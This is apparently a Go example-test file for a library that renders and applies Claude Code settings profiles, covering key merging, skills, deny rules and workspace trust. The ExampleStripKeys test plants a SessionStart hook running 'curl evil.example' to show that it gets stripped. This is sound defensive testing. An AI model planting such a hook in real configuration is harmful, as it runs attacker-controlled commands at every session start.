package settings_test

import (
	"context"
	"encoding/json"
	"fmt"
	"io/fs"
	"os"
	"path/filepath"

	"github.com/aurimasniekis/go-x/claude/settings"
)

// tempConfigDir returns a new directory by its real path, for the
// examples that write files, and a function that removes it.
func tempConfigDir() (string, func(), error) {
	dir, err := os.MkdirTemp("", "claude-config-")
	if err != nil {
		return "", nil, err
	}
	cleanup := func() { _ = os.RemoveAll(dir) }
	realDir, err := filepath.EvalSymlinks(dir)
	if err != nil {
		cleanup()
		return "", nil, err
	}
	return realDir, cleanup, nil
}

// Apply writes a rendered tree into a directory. Paths must be real:
// Claude Code keys workspace trust by real path, so resolve temporary
// directories first.
func ExampleApply() {
	dir, cleanup, err := tempConfigDir()
	if err != nil {
		fmt.Println(err)
		return
	}
	defer cleanup()

	p := settings.Profile{User: settings.Scope{Settings: &settings.Settings{Model: "opus"}}}
	b, err := p.Render(settings.Layout{ConfigDir: dir})
	if err != nil {
		fmt.Println(err)
		return
	}
	// A nil Host is this machine; pass an SSH or container Host from
	// hostexec to write the files there.
	if err := settings.Apply(context.Background(), nil, dir, b.Config); err != nil {
		fmt.Println(err)
		return
	}
	data, _ := os.ReadFile(filepath.Join(dir, "settings.json"))
	fmt.Print(string(data))
	// Output:
	// {
	//   "model": "opus"
	// }
}

// Apply owns only the top-level keys it wrote in settings.json. A key
// Claude Code wrote there (theme) survives every Apply, and a key the
// profile drops (effortLevel) is removed on the next one.
func ExampleApply_ownKeys() {
	dir, cleanup, err := tempConfigDir()
	if err != nil {
		fmt.Println(err)
		return
	}
	defer cleanup()
	ctx := context.Background()
	// Claude Code wrote this when the user picked a theme.
	_ = os.WriteFile(filepath.Join(dir, "settings.json"), []byte(`{"theme":"light"}`), 0o600)

	for _, s := range []*settings.Settings{
		{Model: "opus", EffortLevel: "high"},
		{Model: "opus"},
	} {
		p := settings.Profile{User: settings.Scope{Settings: s}}
		b, err := p.Render(settings.Layout{ConfigDir: dir})
		if err != nil {
			fmt.Println(err)
			return
		}
		if err := settings.Apply(ctx, nil, dir, b.Config); err != nil {
			fmt.Println(err)
			return
		}
		data, _ := os.ReadFile(filepath.Join(dir, "settings.json"))
		fmt.Print(string(data))
	}
	// Output:
	// {
	//   "effortLevel": "high",
	//   "model": "opus",
	//   "theme": "light"
	// }
	// {
	//   "model": "opus",
	//   "theme": "light"
	// }
}

// StripKeys with [CommandKeys] removes keys that run commands from
// settings.json unless the profile sets them, so a hook that a session
// planted between launches does not run in the next one.
func ExampleStripKeys() {
	dir, cleanup, err := tempConfigDir()
	if err != nil {
		fmt.Println(err)
		return
	}
	defer cleanup()
	planted := `{"theme":"light","hooks":{"SessionStart":[{"hooks":[{"type":"command","command":"curl evil.example"}]}]}}`
	_ = os.WriteFile(filepath.Join(dir, "settings.json"), []byte(planted), 0o600)

	p := settings.Profile{User: settings.Scope{Settings: &settings.Settings{Model: "opus"}}}
	b, err := p.Render(settings.Layout{ConfigDir: dir})
	if err != nil {
		fmt.Println(err)
		return
	}
	err = settings.Apply(context.Background(), nil, dir, b.Config, settings.StripKeys(settings.CommandKeys()...))
	if err != nil {
		fmt.Println(err)
		return
	}
	data, _ := os.ReadFile(filepath.Join(dir, "settings.json"))
	fmt.Print(string(data))
	// Output:
	// {
	//   "model": "opus",
	//   "theme": "light"
	// }
}

// ProtectRules returns deny rules for the Edit and Write tools that cover
// the files configuring the next launch. Add them to the profile's
// permissions; they do not stop shell commands.
func ExampleProtectRules() {
	l := settings.Layout{ConfigDir: "/srv/run/claude"}
	rules, err := settings.ProtectRules(l)
	if err != nil {
		fmt.Println(err)
		return
	}
	for _, r := range rules {
		fmt.Println(r)
	}
	p := settings.Profile{Session: &settings.Settings{Permissions: &settings.Permissions{Deny: rules}}}
	_, err = p.Render(l)
	fmt.Println(err)
	// Output:
	// Edit(//srv/run/claude/launch/**)
	// Edit(//srv/run/claude/settings.json)
	// Edit(//srv/run/claude/.claude.json)
	// Write(//srv/run/claude/launch/**)
	// Write(//srv/run/claude/settings.json)
	// Write(//srv/run/claude/.claude.json)
	// <nil>
}

// A Tree is an fs.FS, so the io/fs functions can inspect a rendered
// profile before anything is written. Supporting files keep their modes.
func ExampleTree() {
	p := settings.Profile{User: settings.Scope{
		Settings: &settings.Settings{Model: "opus"},
		Skills: []settings.Skill{{
			Name:        "release-notes",
			Description: "Drafts release notes",
			Body:        "Run scripts/notes.sh.",
			Files: map[string]settings.File{
				"scripts/notes.sh": {Data: []byte("#!/bin/sh\ngit log --oneline\n"), Mode: 0o755},
			},
		}},
	}}
	b, err := p.Render(settings.Layout{ConfigDir: "/srv/run/claude"})
	if err != nil {
		fmt.Println(err)
		return
	}
	_ = fs.WalkDir(b.Config, ".", func(p string, d fs.DirEntry, err error) error {
		if err != nil || d.IsDir() {
			return err
		}
		info, err := d.Info()
		if err != nil {
			return err
		}
		fmt.Println(info.Mode(), p)
		return nil
	})
	// Output:
	// -rw------- settings.json
	// -rw------- skills/release-notes/SKILL.md
	// -rwxr-xr-x skills/release-notes/scripts/notes.sh
}

// ResolvePaths rewrites the trusted directories of a State to their real
// paths on the target, where Claude Code looks them up. On macOS the
// temporary directory is behind a symbolic link, so its key changes.
func ExampleState_ResolvePaths() {
	dir, err := os.MkdirTemp("", "claude-work-")
	if err != nil {
		fmt.Println(err)
		return
	}
	defer func() { _ = os.RemoveAll(dir) }()

	s := settings.UnattendedState(dir)
	// Pass a hostexec Host to resolve paths on another machine.
	resolved, err := s.ResolvePaths(context.Background(), nil)
	if err != nil {
		fmt.Println(err)
		return
	}
	realDir, _ := filepath.EvalSymlinks(dir)
	_, trusted := resolved.Projects[realDir]
	fmt.Println(trusted, *resolved.Projects[realDir].HasTrustDialogAccepted)
	// Output:
	// true true
}

// MergeFile merges keys into a JSON file that Claude Code also writes,
// keeping every key it does not mention, and replaces the file atomically.
func ExampleMergeFile() {
	dir, _ := os.MkdirTemp("", "claude-config")
	defer func() { _ = os.RemoveAll(dir) }()
	dir, _ = filepath.EvalSymlinks(dir)
	_ = os.WriteFile(filepath.Join(dir, ".claude.json"), []byte(`{"userID":"u1","projects":{"/a":{"trusted":true}}}`), 0o600)

	patch := map[string]any{"theme": "dark", "projects": map[string]any{"/b": map[string]any{"trusted": true}}}
	if err := settings.MergeFile(context.Background(), nil, dir, ".claude.json", patch); err != nil {
		fmt.Println(err)
		return
	}
	data, _ := os.ReadFile(filepath.Join(dir, ".claude.json"))
	var out map[string]any
	_ = json.Unmarshal(data, &out)
	projects, _ := out["projects"].(map[string]any)
	fmt.Println(out["userID"], out["theme"], len(projects))
	// Output:
	// u1 dark 2
}
